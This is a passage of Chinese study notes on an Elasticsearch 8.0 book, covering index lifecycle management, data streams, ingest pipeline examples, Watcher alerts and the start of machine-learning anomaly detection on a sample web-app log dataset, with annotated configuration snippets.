> **并非所有数据集都以同样方式老化**。**数据分层不适用于产品搜索或全文搜索用例**（那些场景里文档是**随年龄增长被查询得更少**，但并没有"时间窗"语义）。
> **一般来说，数据生命周期概念适用于时序数据，但某些用例可能不同。**

**索引随年龄在 tier 间迁移的过程，由一个叫 index lifecycle management 的特性管理。**

##### 4.3.2 Index Lifecycle Management（p124）

**ILM policy** 可配置以定义索引生命周期中的**各个阶段**（如 **hot、warm、cold、delete** 等）以及**数据在这些阶段间转换时要执行的动作**。

> [!note] 前提认知（p124）
> **索引是 ES 中管理数据的原子单位**。索引一般按你的索引策略存储相关文档，并且**能承载的文档数有上限**（取决于主分片数）。

**ILM 的三个核心概念**（必背）：

| 概念 | 说明 |
|---|---|
| **Bootstrap index** | 使用**普通索引 + ILM** 时，**必须手工创建的初始索引**，用于承接并维持持续的数据流。**data stream 支撑的索引不需要手工创建这个索引**。 |
| **Write alias** | 消费方不知道当前哪个是 active write index，**write alias 提供了一种与当前 active write index 交互的透明方式**；**ILM 自动维护 write alias 并指向当前 active write index**。 |
| **Index rollover** | 由于索引被当作数据单位，**rollover = 创建一个新索引，并把 write alias 改指向新索引**；此动作使前一个索引进入**只读（或极少更新）状态**。触发条件：**最大索引大小、最大文档数、或最大索引年龄**。 |

> [!info] 建议复习原书图表：第 125 页 - 图 4.8 Indexing and search request routing
> 核心结论：**写入永远打向 write alias，搜索打向覆盖全部索引的模式**——ILM 通过"移动 alias 指向"把"无限增长的数据流"切成"一个个有界的索引"。

**配置一个 ILM 管理的索引（4 步）**：

**第 1 步 —— 创建 ILM policy**（定义 hot、warm、delete 三个阶段）：

```json
PUT _ilm/policy/logs-policy
{
  "policy": {
    "phases": {
      "hot": {
        "actions": {
          "rollover": {
            "max_age": "30d",
            "max_size": "50gb"
          }
        }
      },
      "warm": {
        "min_age": "1d",
        "actions": {}
      },
      "delete": {
        "min_age": "10d",
        "actions": {}
      }
    }
  }
}
```

该 policy 的行为（p126）：

- **(a) hot 阶段**：每 **50 GB** 数据、或每 **30 天**（**以先到者为准**）rollover 一次。
- **(b) warm 阶段**：从 hot **rollover 之后 1 天**，索引移到 warm 阶段（并分配到 warm 节点）。
- **(c) delete 阶段**：**进入 warm 阶段后 10 天**，索引进入 delete 阶段并被从集群删除。

**第 2 步 —— 创建引用该 ILM policy 的索引模板**：

```json
PUT _index_template/web-logs
{
  "index_patterns": ["ilm-web-logs*"],
  "template": {
    "settings": {
      "number_of_shards": 1,
      "number_of_replicas": 1,
      "index.lifecycle.name": "logs-policy ",
      "index.lifecycle.rollover_alias": "ilm-web-logs"
    }
  }
}
```

**第 3 步 —— 创建 bootstrap index 并开始写入**：

```json
PUT ilm-web-logs-000001
{
  "aliases": {
    "ilm-web-logs":{
      "is_write_index": true
    }
  }
}
```

**第 4 步 —— 写入一条样本文档**：

```json
POST ilm-web-logs/_doc
{
  "timestamp": "2021-02-14T13:00:00.000Z",
  "log": "server is up"
}
```

**手动 rollover**（即使 ILM 条件未满足也可以）：

```json
POST ilm-web-logs/_rollover

GET _cat/indices/ilm-web-logs*?v     // 查看 ilm-web-logs 的所有索引
GET ilm-web-logs*/_search            // 搜索所有相关索引
```

> [!note] 什么时候需要手动 rollover（p128）
> 一个典型场景：**某个数据源的 index template / mapping 需要更新时** —— 先 rollover，新索引才会用上新模板。
> （**mapping 不可原地修改**，这与第 3 章的知识点直接呼应。）

> [!warning] 原文笔误（p127）
> `"index.lifecycle.name": "logs-policy "` —— **policy 名末尾多了一个空格**。ES 会按带空格的名字去找 policy，导致找不到 `logs-policy`。**实际使用时应去掉尾部空格**。

> [!info] 建议复习原书图表：第 128 页 - 图 4.9 Successful rollover of a data stream；图 4.10 Indices associated with ilm-web-logs
> 核心结论：rollover 后旧索引变为只读、新索引（`ilm-web-logs-000002`）成为 `is_write_index`；**搜索时用 `ilm-web-logs*` 一次性覆盖全部**。
> （注：原书图 4.9 标题写的是 "data stream"，但该示例用的是**普通索引 + alias**，并非 data stream —— **图题与示例不一致**。）

##### 4.3.3 Using data streams to manage time series data（p128）

**data stream 的价值**：建立在 ES 核心 ILM 特性之上，**让"开始摄入并消费时序数据"变得显著更简单**，同时**自动建立并维护 ILM 相关组件**；并且提供**单一/统一的资源名**来写入和消费数据，**把底层 ES 索引的复杂性对消费方隐藏**。

**创建 data stream 的前置条件**：

**1. 创建 ILM policy**（同上节）。

**2. 创建启用 data stream 的索引模板**（索引模式需匹配要创建的 data stream 名）：

```json
PUT /_index_template/logs-datastream
{
  "priority": 200,
  "index_patterns": [ "logs-datastream*" ],
  "data_stream": { },
  "template": {
    "settings": {
      "index.lifecycle.name": "logs-policy"
    }
  }
}
```

> [!note] `priority` 的作用
> **当一个索引模式与多个索引模板重叠时**，用 `priority` 决胜 —— **priority 最高的模板生效**。

**3. 创建 data stream**：

```json
PUT /_data_stream/logs-datastream-web-server
```

之后就可以像操作任何索引一样读写该 data stream，**无需关心数据实际在哪**。组成 data stream 的索引称为 **backing indices**，它们是**隐藏索引（hidden indices）**：

```json
GET _data_stream/logs-datastream-web-server
```

> [!warning] 两条硬约束（p130，必背）
> 1. **只有时序数据能写入 data stream。**
> 2. **只有 active write index 能接受新文档**（一个 data stream 中）。

> [!info] 建议复习原书图表：第 130 页 - 图 4.11 Data stream information
> 核心结论：data stream 对外是**一个名字**，对内是**若干隐藏的 backing index + 自动生成并维护的 rollover/ILM**——**8.0 时代时序数据（日志/指标）的默认推荐形态**。

#### 4.4 Manipulating incoming data with ingest pipelines（p130）

> [!note] 为什么必须在入库前处理（p130）
> ES 是 **"schema on write"** 的数据存储。文档一旦被索引，**已索引的字段名和值就不能更改，除非 reindex**。因此**文档必须在摄入前被解析、转换和清洗**。

**runtime fields**（p130）：可在**查询时**计算或求字段值；能用于搜索时操纵和转换字段值，但**在大量搜索请求上运行代价高、耗时**。
**定位：用于对数据施加临时或一次性的变更，而不是在每个搜索请求上用。**

**Ingest Pipeline 的定位**（p131）：

- 当**不使用 **Logstash** 这类 ETL 工具**时，ingest pipeline 提供**轻量且便捷**的数据转换与操纵功能。
- 因为 ingest pipeline **跑在 ES 节点上**，它能**随集群轻松扩展，且没有任何额外的管理开销**。
- processor 完整清单：`https://www.elastic.co/guide/en/elasticsearch/reference/8.0/processors.html`

##### 4.4.1 创建与测试 ingest pipeline（p131）

```json
// 1. 创建
PUT _ingest/pipeline/logs-add-tag
{
  "description": "Adds a static tag for the environment the log originates from",
  "processors": [
    {
      "set": {
        "field": "environment",
        "value": "production"
      }
    }
  ]
}
```

```json
// 2. 用测试文档试跑
POST _ingest/pipeline/logs-add-tag/_simulate
{
  "docs": [
    {
      "_source": {
        "host.os": "macOS",
        "source.ip": "10.22.11.89"
      }
    }
    ]
}
```

**让文档走 pipeline 的两种方式**（p132）：

```json
// 方式 A：在 indexing / bulk 请求里指定 pipeline
POST log-index/_doc?pipeline=logs-add-tag
{
  "host.os": "windows 10",
  "source.ip": "113.121.143.90"
}
```

```json
POST _bulk
{ "index" : { "_index" : "log-index", "_id" : "1", "pipeline": "logs-add-tag" } }
{ "host.os" : "windows 7", "source.ip" : "10.0.0.1" }
```

```json
// 方式 B：把 pipeline 设为索引的 default_pipeline
PUT log-index/_settings
{
  "index.default_pipeline": "logs-add-tag"
}
```

> [!note] `default_pipeline` **也可以像其他 index setting 一样，通过索引模板设置**（p134）——这样新建索引自动带上 pipeline。

```json
// 之后不带任何 pipeline 参数写入即可
POST log-index/_doc/
{
  "host.os": "linux",
  "source.ip": "10.10.10.1"
}
```

> [!info] 建议复习原书图表：第 132 页 - 图 4.12 Transformed state of the test document；第 133 页 - 图 4.13 Documents with the tags successfully applied
> 核心结论：`_simulate` 是**在不真正写入的前提下验证 pipeline** 的标准手段；**`?pipeline=`（单次）/ `default_pipeline`（索引级）/ bulk 里的 `pipeline` 字段**是三种挂接方式，优先级要分清。

##### 4.4.2 Common use cases for ingest pipelines（p134）

代码仓库 `Chapter4/ingest-pipelines` 目录含下面各用例的 simulate 截图。

**用例 1 —— 解析日志消息并提取有用字段**（用 `dissect`）：

输入：

```
"10:12:05 HTTP Monitor production is in GREEN state"
"10:12:05 HTTP Monitor production is in RED state"
```

从 `message` 字段中提取 `time`、`monitor.name`、`monitor.state`；`monitor.state` 转小写；**移除原始 `message` 字段**。

```json
"processors": [
  {
    "dissect": {
      "field": "message",
      "pattern": "%{time} HTTP Monitor %{monitor.name} is in %{monitor.state} state"
    }
  },
  {
    "lowercase": {
      "field": "monitor.state"
    }
  },
  {
    "remove": {
      "field": "message"
    }
  }
]
```

**用例 2 —— 按字段值给文档打标签**（用 `set` + `if` 条件）：

输入：

```json
{ "environment": "production", "subnet": "CTS-01", "classification": "secret" }
{ "environment": "production", "subnet": "ATT-01", "classification": "unclassified" }
```

```json
"processors": [
  {
    "set": {
      "if": "ctx.classification=='secret' && ctx.subnet=='CTS-01'",
      "field": "tag",
      "value": "protected"
    }
  }
]
```

**用例 3 —— 丢弃不想要的日志事件**（`script` 标记 + `drop`）：

输入：

```json
{ "environment": "production", "subnet": "CTS-01", "event_code": "AS-32" }
{ "environment": "production", "subnet": "ATT-01", "event_code": "AS-29" }
```

```json
"processors": [
  {
    "script": {
      "source": """
      def disallowedCodes = ["AS-29","BA-23" ...]
      if (disallowedCodes.contains(ctx.event_code)){
        ctx.tag = "drop";
      }
      """
    }
  },
  {
    "drop": {
      "if": "ctx.tag == 'drop'"
    }
  }
]
```

**用例 4 —— 按字段值把文档路由到正确的索引**（设置 `_index`）：

输入：

```json
{ "environment": "production", "application": "apache" }
{ "environment": "dev",       "application": "apache" }
```

```json
"processors": [
  {
    "set": {
      "field": "_index",
      "value": "{{application}}-{{environment}}"
    }
  }
]
```

**用例 5 —— 脱敏：剔除敏感信息（如支付卡号）**（`gsub` + 正则）：

输入：

```json
{ "message": "Customer A1121 paid with 5555555555554444" }
{ "message": "Customer A1122 paid with 378282246310005" }
```

```json
"processors": [
  {
    "gsub": {
      "field": "message",
      "pattern": "\\b(?:3[47]\\d|(?:4\\d|5[1-5]|65)\\d{2}|6011)\\d{12}\\b",
      "replacement": "xxxx-xxxx-xxxx-xxxx"
    }
  }
]
```

> [!note] 该正则覆盖的卡种：`3[47]\d` → **Amex**；`4\d` → **Visa**；`5[1-5]` → **Mastercard**；`65` / `6011` → **Discover**。

**用例 6 —— 基于 enrichment index 富化文档**（`enrich` processor + Enrich policy）：

```json
// 建富化索引
PUT sensors
{
  "mappings": {
    "properties": {
      "sensor.id":       { "type": "keyword" },
      "sensor.type":     { "type": "keyword" },
      "sensor.location": { "type": "geo_point" }
    }
  }
}
```

```json
// 灌入传感器数据
POST sensors/_doc/
{ "sensor.id": "ANZ3431", "sensor.type": "humidity",    "sensor.location": "-37.938009, 144.923652" }
POST sensors/_doc/
{ "sensor.id": "ANZ3231", "sensor.type": "temperature", "sensor.location": "-35.409301, 131.196086" }
```

```json
// 创建 Enrich policy：用什么源字段去匹配富化索引的哪个字段，带出哪些字段
PUT _enrich/policy/sensors-lookup
{
  "match": {
    "indices": "sensors",
    "match_field": "sensor.id",
    "enrich_fields": ["sensor.type","sensor.location"]
  }
}
```

```json
// 执行 policy —— 会构建一个为 lookup 优化过的内部 ES 索引
POST _enrich/policy/sensors-lookup/_execute
```

```json
"processors": [
  {
    "enrich": {
      "policy_name": "sensors-lookup",
      "field": "sensor.id",
      "target_field": "sensor"
    }
  }
]
```

> [!warning] 易错点：Enrich policy 必须"执行"才生效（p140）
> **只有执行 policy 后，enrichment index 的改动才会生效**。若富化索引会定期更新，**需要把 policy 执行设成定时任务（scheduled job/task）定期跑**。
> 这是 ingest pipeline 富化功能最常见的坑：**改了源索引却没重跑 policy，富化结果还是旧的**。

> [!note] 原文缺失（p140）
> 原书此处文字为 "Now that the enrichment index has been created and the policy has been configured, we can test the ingest pipeline. The ingest pipeline should look as follows:{...}" —— **"should look as follows" 之后直接跟了输入文档 JSON，pipeline 定义的引导句缺失**。此处按上下文整理。

**用例 7 —— 用 geo 信息富化公网 IP**（`geoip` + `rename`）：

输入：

```json
{ "source_ip": "194.121.12.154" }
```

```json
"processors": [
  {
    "geoip": {
      "field": "source_ip",
      "target_field": "source.geo"
    }
  },
  {
    "rename": {
      "field": "source_ip",
      "target_field": "source.ip"
    }
  }
]
```

> [!note] 为什么最后要 rename
> `geoip` 匹配用的字段名是 `source_ip`，而 **ECS 规范里应叫 `source.ip`** —— 这个 pipeline 同时演示了"**富化 + 改名以符合 ECS**"这一经典组合。

#### 4.5 Responding to changing data with Watcher（p141）

- 前面学到的**搜索、聚合、转换**能力既支撑**用户驱动的数据探索与可视化**（Kibana 等前端工具），**同样也可以用来为入库数据提供自动化的告警与响应动作**。

**Watcher 能应对的三类常见告警场景**（p142）：

| 类别 | 例子 |
|---|---|
| **对含特定值的单个事件告警** | (a) `event.severity: critical` 时告警<br>(b) `disk_free < 1GB` 时告警 |
| **匹配过滤条件的事件数超过阈值时告警** | (a) 最近 5 分钟内出现 **10 个或更多** `event.severity: critical` 事件<br>(b) 最近 5 分钟内**每个用户名**出现 **5 次或更多** `login_failed` 事件 |
| **指标聚合值超过某阈值时告警** | 最近 5 分钟内**每台主机的平均 `cpu.usage` 超过 70%** |

**Watcher 的能力清单**（p142）：

1. **基于时间间隔触发并执行** Watcher 任务（trigger）
2. **从 ES 索引和 HTTP API 请求获取数据作为 input**；**一个告警上下文内支持多个 input**
3. **对 input 数据用条件逻辑求值**，决定是否执行 action（condition）
4. **可选地转换 input 数据**后再跑 action（transform）
5. **执行 action 响应数据**：**发邮件、执行 webhook 请求、把文档索引进 ES 索引**（当 condition 求值为 true 时）

> [!note] 实时告警的价值（p142）
> **系统故障、安全事件或性能问题可被自动检测**，必要的修复步骤可**由系统在无人干预下执行**；需要时通知 on-call 团队；**事件的历史记录可保存在 ES 索引上**以供进一步可视化和分析。
> 复杂用例还可**结合数据中的实时变化 + 系统/实体的历史告警记录**——这样**保留了告警周围的历史上下文**，从而能被更恰当地响应。

> [!note] Watcher vs Kibana Alerting（p143 Note，重要对比）
> **Kibana Alerting 提供与 ES Watcher 类似的告警能力**，且**内置于 Kibana 的 observability 与 security 等解决方案中，提供 UI 驱动的告警工作流**。
> **Watcher 支持更复杂的告警规则**，**可与 Kibana Alerting 按需并用**。Kibana Alerting 详见第 8 章。

##### 4.5.1 Getting started with Watcher（p143）

可用 **`_watcher` API** 或 **Kibana 的 Watcher UI** 创建与测试 watch。

```json
PUT _watcher/watch/test-watch
{
  "trigger": { "schedule": { "interval": "5m" } },
  "input": {
    "simple": {
      "run_action": true
    }
  },
  "transform": {
      "script" : "return [ 'action_result' : 'Action executed' ]"
  },
  "actions": {
    "write_to_index": {
      "index": {
        "index": "test-watcher-alerts"
      }
    }
  }
}
```

结构说明：

1. **每 5 分钟触发**一次，input 是一个**简单的 JSON body**
2. 一条标识 watch 成功执行的文档被写入名为 **`test-watcher-alerts`** 的 ES 索引

```json
// 3. 测试执行
POST _watcher/watch/test-watch/_execute
```

> [!note] 执行响应的调试价值（p144）
> 响应里包含**实际 input 数据、condition 求值结果、以及每个 action 的执行结果**。

> [!info] 建议复习原书图表：第 144 页 - 图 4.14 Sample Watcher execution response
> 核心结论：`_execute` 是**不等 schedule、立即跑一次**的调试入口；**看响应里的 condition 结果与 action 结果就能定位"为什么没告警"**。

##### 4.5.2 Common use cases for Watcher（p145）

代码在 `Chapter4/watcher` 目录，每个例子（编号 X）含三个文件：

| 文件 | 内容 |
|---|---|
| `watcherX-data.json` | 把所需数据灌入 ES 的请求 |
| `watcherX.json` | Watcher 告警的配置 |
| `watcherX-response.json` | 运行告警后预期的响应示例 |

**先加载这个把 `@timestamp` 设为当前时间的 ingest pipeline**（用于模拟"活数据"）：

```json
PUT _ingest/pipeline/current-time
{
  "processors": [
    {
      "set": {
        "field": "@timestamp",
        "value": "{{_ingest.timestamp}}"
      }
    }
  ]
}
```

> [!warning] 原文重复（p145 vs p146）
> 原书在 **p145** 已经给出 `PUT _ingest/pipeline/current-time` 的完整定义并说明用途，随后 **p146** 又**一字不差地重复了一遍**（"To test the watcher alerts in this section, load the following ingest pipeline..."）。**属原文重复，不是两个不同的 pipeline**。

**用例 1 —— 最近 2 分钟内 HTTP 500 事件超过 10 条则写入告警索引**：

```json
PUT _watcher/watch/watch-1
{
  "metadata": { "watcher-name": "http-500-threshold" },
  "trigger": { "schedule": { "interval": "2m"}},
  "input": {
    "search": {
      "request": {
        "indices": "web-logs",
        "body": { "size": 0,
          "query": { /* All HTTP 500 events in last 2 mins */}
        }
      }
    }
  },
  "condition": { /* True if more than 10 hits found */ },
  "actions": {
    "index_action": {
      "transform": { /* Create the alert document */ },
      "index": { "index": "test-watcher-alerts" }
    }
  }
}
```

**用例 2 —— 最近 2 分钟内 HTTP 响应平均字节数超过 200 则告警**（metric 聚合阈值）：

```json
PUT _watcher/watch/watch-2
{
  "trigger": { ... },
  "input": {
    "search": {
      "request": { "indices": "web-logs",
        "body": { /* Avg HTTP response bytes in the last 2 minutes */ }
   }
  },
  "condition": { /* True if value > 200 */ },
  "actions": { /* Create and index the alert */}
}
```

**用例 3 —— 把 HTTP referrer 为 amazon.com 的事件提取到告警索引**（用 `wildcard`）：

```json
PUT _watcher/watch/watch-3
{
  "trigger": { /* Every 2 mins */},
  "input": {
    "search": {
      ...
      {
        "wildcard": {
           "http.request.referrer": "*amazon.com*"
        }
      }
      ...
  },
  "condition": {/* True if more than 10 hits found */ },
  "actions": {
    "index_action": {
      "transform": {
        "script": """
        /* Collect all hits and enrich with alert info */
      """
      },
      "index": { "index": "test-watcher-alerts"}
    }}
}
```

**用例 4 —— 给管理员发邮件报告：过去一天中任意 2 分钟区间内产生超过 45 次 HTTP 请求的用户，并附带每用户的响应字节总和**（多 action：index + email）：

```json
PUT _watcher/watch/watch-4
{
  "trigger": { /* Every 2 mins */},
  "input": {
    ...
        "body": { "size": 0,
          "query": { /* Events from the last 2 mins */},
          "aggs": {
            /* Get breakdown of all users, bytes received, and requests sent for every 2-minute interval*/
     }
  },
  "condition": {
    "script": { /* Return true if any time intervals exist*/ }
  },
  "transform": {
    "script": """
        /* Create a list of offending usernames along with required metrics*/
      """
  },
  "actions": {
    "index_action": { /* Index the alert */ },
    "email_action": { /* Send the email */ }
}}
```

> [!note] Watcher 五段式骨架（归纳，必背）
> **`trigger`（调度）→ `input`（取数：search / simple / http）→ `condition`（是否触发）→ `transform`（可选，加工）→ `actions`（index / email / webhook）`**
> 用例 4 额外演示了 **一个 watch 可以有多个 action**，以及 **condition 也可以用 script**。

#### 4.6 Summary（p149）

> [!question] 第 4 章自测
> 1. Metric 与 Bucket 聚合的区别？各举 3 例。聚合被哪 3 类 ES 功能重度使用？
> 2. `size=0` 的作用？搜索请求里 `query` 段与 `aggs` 段分别负责什么？
> 3. 时序数据的 3 个特征？数据价值随时间如何变化？为什么说数据分层不适合全文搜索用例？
> 4. ILM 的 hot/warm/cold/delete 阶段？`min_age` 是相对什么计时的？
> 5. Bootstrap index / Write alias / Index rollover 三个概念？rollover 的三个触发条件？
> 6. 什么时候需要手动 rollover？为什么？
> 7. data stream 相比"普通索引 + alias + ILM"简化了什么？创建它的 3 个前置步骤？
> 8. data stream 的两条硬约束？backing index 是隐藏索引吗？
> 9. 为什么 ES 必须在 write 时就把数据处理好？runtime fields 的定位与代价？
> 10. ingest pipeline 的三种挂接方式？
> 11. 7 个 ingest pipeline 用例分别用了哪些 processor？（dissect / lowercase+remove / set+if / script+drop / set _index / gsub / enrich / geoip+rename）
> 12. Enrich policy 为什么必须 `_execute`？改了源索引怎么办？
> 13. Watcher 能应对哪三类告警场景？五段式骨架是什么？
> 14. Watcher 与 Kibana Alerting 的区别与关系？

---

### 第 5 章 Running Machine Learning Jobs on Elasticsearch（p151）

> [!abstract] 本章主线
> 上一章用**规则（rules/alerts）**检测数据变化；本章用**机器学习**去找**数据中的未知（unknowns）**并理解**基于规则的方法无法捕捉的趋势**。
> 四个主题：**为 ML 准备数据** → **时序数据的单/多指标异常检测** → **有监督分类** → **对入库数据做 ML 推理**。

> [!tip] 本章覆盖（p151-152）
> - Preparing data for machine learning
> - Running single- and multi-metric anomaly detection jobs on time series data
> - Classifying data using supervised machine learning models
> - Running machine learning inference on incoming data

> [!note] 原书自我限定（p151）
> 机器学习是一个**内容密集的学科**，理论与实践概念都很广。本章**只聚焦在 ES 上运行 ML job 的一些较重要的方面**，不覆盖 ML 理论全貌。

#### 5.1 Technical requirements（p152）

#### 5.1 Technical requirements（p152）

要使用 ML 特性，**集群中必须至少有一个带 `ml` 角色的节点**：

- **单节点默认设置**下该角色**已启用**，无需额外配置。
- **自定义角色**的节点，需在 `elasticsearch.yml` 里加上：

```yaml
node.roles: [data, ml]
```

#### 5.2 The value of running machine learning on Elasticsearch（p152）

**规则法的边界**：dashboard/可视化支撑**用户驱动的探查**；**Watcher 与 Kibana alerting** 让用户在数据**以预定义或预期方式**变化时自动采取行动。但**很多数据源呈现的趋势或洞察很难被表达成预定义规则或查询**。

**原书示例（p152，很有代表性）**：

1. 日志平台用 agent 从环境中约 **5,000 个端点**采集应用日志。
2. 应用每完成一笔事务就产生一行日志。
3. 打完一次软件补丁后，**一小部分端点**开始**间歇性、暂时性**地写日志失败（**机器没有整体故障**，因为是间歇性的）。
4. 平台**确实看到整体日志吞吐下降**，但**下降不够剧烈**，既触发不了预定义告警，也引不起运维人员注意。

> [!note] ML 为什么能抓住这种问题（p152）
> **ML 模型可以为每个数据源的日志量在一段时间（或一个 season）内建立基线**，学习其中**正常的变化与波动**。故障发生时，**新观测值落在模型的预期范围之外 → 判定为异常**。
> 这类失败**用标准告警逻辑极难检测，用异常检测却极易发现**。

##### 5.2.1 本章贯穿示例：webapp 数据集（p153）

场景：web 服务器记录一个**面向互联网的 web 应用**的所有请求；使用者包括**居家办公（因而在公司网络之外）的员工**和**系统管理员**。

**灌数据**：

```bash
# 1. 进入 Chapter5/dataset，加载索引模板与 ingest pipeline
./load.sh          # 按提示输入 ES 集群 URL、用户名、密码

# 2. 用 Logstash 灌入 webapp.csv（先改 webapp-logstash.conf 里的凭据）
logstash-8.0.0/bin/logstash -f webapp-logstash.conf < webapp.csv

# 3. 确认数据
GET webapp/_search
```

**在 Kibana 上建 data view**（p154）：

1. 左上角导航菜单 → **Stack Management**
2. **Kibana** 区 → **Data Views** → **Create data view**
3. 名字填 **`webapp`** → Next step
4. **时间字段选 `@timestamp`** → Create data view

> [!note] data view 是什么（p155）
> **Kibana 上的 data view 映射到 ES 上的一个或多个索引**，为 Kibana 提供**字段与 mapping 信息**以启用可视化功能。详见第 8 章。

在 **Discover** 里用日历图标选时间范围 —— **本数据集包含 2021-03-06 到 2021-03-11 的事件**。

> [!info] 建议复习原书图表：第 153 页 - 图 5.1 Sample logs from a web application；第 154 页 - 图 5.2 Stats from the webapp index；图 5.3 Create data view on Kibana；第 155 页 - 图 5.4 webapp documents on Discover
> 核心结论：本章所有 ML job 都基于 **`webapp` 这一个索引 + 一个 data view** —— 说明 **ML 的前置条件其实是"数据已经在 ES 里且 mapping 正确"**。

#### 5.3 Preparing data for machine learning jobs（p155）

两条准备原则：

1. **确保 index mapping 被准确定义**（ML job 要靠字段值来建基线与识别异常）。
2. **把复杂字段解析拆分成各自的子字段**（用 ETL 工具或 ingest pipeline），以便在 ML job 中使用。

**Data Visualizer**（ML app 内置）：可可视化你准备跑 job 的索引，**确认 mapping 与取值符合预期**；UI 会**列出所有字段、数据类型，以及适当情况下的一些样本值**。

操作步骤（p156）：

1. 打开 Kibana 的 **machine learning app** → **Data Visualizer** 标签页
2. 选择上一节创建的 **`webapp` data view**
3. 点 **Use full webapp data** —— 自动把时间范围过滤器更新为数据集的完整时长
4. 检查索引中的字段，确认所有字段都按预期映射；**探查文本字段的取值与分布、数值字段的统计摘要**，以理解该如何组织你的 ML job

> [!info] 建议复习原书图表：第 156 页 - 图 5.5 Data Visualizer UI on the machine learning app
> 核心结论：**跑 ML job 之前先用 Data Visualizer 体检一遍 mapping**——字段被误映射（如数值被映射成 keyword）是 ML job 失败/无意义的首要原因。

#### 5.4 Machine learning concepts（p156）

用哪种 ML 技术**取决于你的数据和要解决的用例**，归结为"**你在向数据问什么问题**"。大致分两类：

##### 5.4.1 Unsupervised learning（p157）

- **无需任何外部标注或打标**，自主学习数据中的模式与趋势；**无需人工干预**即可提取出**原本难以发现的行为**。
- 工作原理（高层）：**分析字段值的函数**（随时间、或跨一系列文档）以建立**行为基线（baseline / norm）**；**新字段值与基线比较（含误差范围）**；**落在预期范围之外的点被归类为异常**。
- **若模型已分析足够数据以捕捉数据集的季节性（seasonality）**，还可**预测未来时间区间的字段值**。

**适用场景**：

1. 识别**指标数据中的意外变化**
2. **不依赖刚性阈值**检测 erratic（反复无常的）行为
3. **可能没有预定义检测规则的未知安全威胁**

> [!note] ES 把上述无监督用例实现为 **时序异常检测（time series anomaly detection）** 与 **离群点检测（outlier detection）** 两个特性。

##### 5.4.2 Supervised learning（p157）

- 用**带标签的训练数据**训练模型，标签告诉算法"**给定输入数据，结果或观测值是什么**"。
- 适用于**你知道问题的输入与输出、但不一定知道怎么解**的场景。
- 原理：分析数据集中的**关键特征与对应的输出值**，并**产生它们之间的映射**；该映射可用于**对新的、未见过的输入预测输出值**。

**适用场景**：

1. 从审计日志中**标记/分类欺诈交易**
2. 根据当前使用模式**预测客户流失（churn）概率**
3. 从活动日志中**识别潜在恶意活动或滥用**

> [!note] **Data Frame Analytics** 标签页提供两类有监督能力（p158）：
> - **Classification（分类）** —— 把数据预测/归类到各个类别
> - **Regression（回归）** —— 基于字段间的关系**预测字段的取值**

#### 5.5 Looking for anomalies in time series data（p158）

> [!abstract] 三个递进的 job
> `webapp` 索引里怀疑有"不期望的活动"（可能是完全无害的，也可能有恶意后果）。本节用**一系列 ML job**来理解与分析这些活动：
> **单指标（事件率）→ 多指标（数据传输入出量）→ Population（单个源 IP vs 全体 IP）**。

##### 5.5.1 Looking for anomalous event rates in application logs（p158）

目标：用 **single-metric job** 为"应用正常运行时产生的日志事件数"建立基线。

配置步骤（p158-159）：

1. 导航菜单打开 **machine learning app** → **Anomaly Detection** 标签页
2. **Create job** → 选 `webapp` data view（**也可选一个已保存的、带预定义过滤器的 search** 来收窄 job 使用的数据）
3. 创建 **single-metric** job（一开始只关心 event rate）
4. **Use full webapp data** → Next
5. 下拉框选 **Count(Event Rate)**。**Count 函数同时考虑高计数与低计数异常**，两者从分析角度都有意思。函数全清单：`https://www.elastic.co/guide/en/machine-learning/8.0/ml-functions.html`
6. **bucket span** 决定时序数据如何被分组用于分析：
   - **更小的 bucket span** → 分析更细粒度、桶数更多（**因此需要更多计算/内存资源**）
   - **更大的 bucket span** → 事件组更大，**不太极端的异常可能被抑制（suppressed）**
   - **UI 可以帮你估算一个理想的 bucket span**
   - **本例用 `1m`（1 分钟）** → Next
7. 提供 **job ID**（job 的唯一标识），本例用 **`event-rate-1m`** → Next
8. 配置通过校验后 → Next
9. 复核 job 配置摘要 → **Create Job**
10. job 会跑几秒（真实大数据集更久），UI 显示进度
11. 点 **View results** 打开 **metric viewer** 窗口探索数据趋势

**Single Metric Viewer 图表读法**（p160，必背）：

| 元素 | 含义 |
|---|---|
| **实线** | 被分析指标（event rate）的变化 |
| **圆形标注** | 任意给定桶中检测到的异常；标注显示**异常发生的时间桶、score、实际观测值、以及上下界** |
| **蓝色区域图** | 基于观测值的**异常误差范围（margin of error）** |
| **图下方的表格** | 检测到的异常明细：**score、使用的异常检测器类型（本例为 count）、observed vs expected 值、以及量化 observed/expected 差异的描述** |

**结论**（p161）：

- 系统上的 **event rate 大多非常一致**。
- **2021-03-07 05:30** 开始出现**剧烈事件尖峰**，导致检测到**两个强异常**。**峰值时 event rate 是正常值的 38 倍**。
- 异常尖峰**在一小时内消退**，其余时间活动恢复正常。**未检测到低计数异常** —— 说明**尖峰之后应用可用性未受影响**。

> [!info] 建议复习原书图表：第 159 页 - 图 5.6 Single-metric job summary；第 160 页 - 图 5.7 Single Metric Viewer UI；第 161 页 - 图 5.8 Tabular view of anomalies
> 核心结论：**"没有检测到低计数异常"和"检测到了高计数异常"是两个独立信号**——前者排除了"服务挂掉"，后者指出"有人在猛刷"。这种双向读取是单指标 job 的精髓。

##### 5.5.2 Looking for anomalous data transfer volumes（p161）

动机：上一个 job 显示**请求数（event rate）出现意外尖峰**；进一步理解其影响的一个办法是**分析应用发送与接收的数据量** → 用 **multi-metric** job。

配置步骤（p161-162）：

1. **Anomaly Detection** 标签页 → **Create job**
2. 选 `webapp` data view → Next
3. 创建 **multi-metric** job
4. **Use full webapp data** → Next
5. **Add metric** 下拉框选 **`Mean(http.request.bytes)`** —— 用 **mean** 是因为**关心单笔交易的异常性质**；另一个 job 里也可以分析该指标的 **sum**，以检测"**由许多看起来正常的交易构成的**"异常模式
6. 同样下拉框选 **`Mean(http.response.bytes)`**
7. **split field** 可用于**对数据集分区并独立建模每个子集** —— 选 **`url.path`**，以便**分别分析每个应用路径的访问模式**
8. **Influencers（影响者）** = 可能对被分析指标产生影响的字段；通常能为异常**提供上下文**，并**有助于归因**。选：
   - **A. `url.path`**
   - **B. `source.ip`**
   - **C. `source.geo.country_name`**
9. **bucket span 用 `2m`** → Next
10. 提供 job ID，本例用 **`bytes-in-out`**
11. 通过校验 → 下一步
12. **Create Job** 开始分析
13. **View results** → 打开 **Anomaly Explorer**。**热力图**按 influencer 值细分显示给定时间桶的异常分数（本例按 `url.path` 分组，分析时可用下拉框切换）
14. 热力图下方表格列出所有识别到的异常：**使用的 detector、influencer 字段的值、actual 与 typical 值**

**结论**（p164，这段很关键，是完整的攻击还原）：

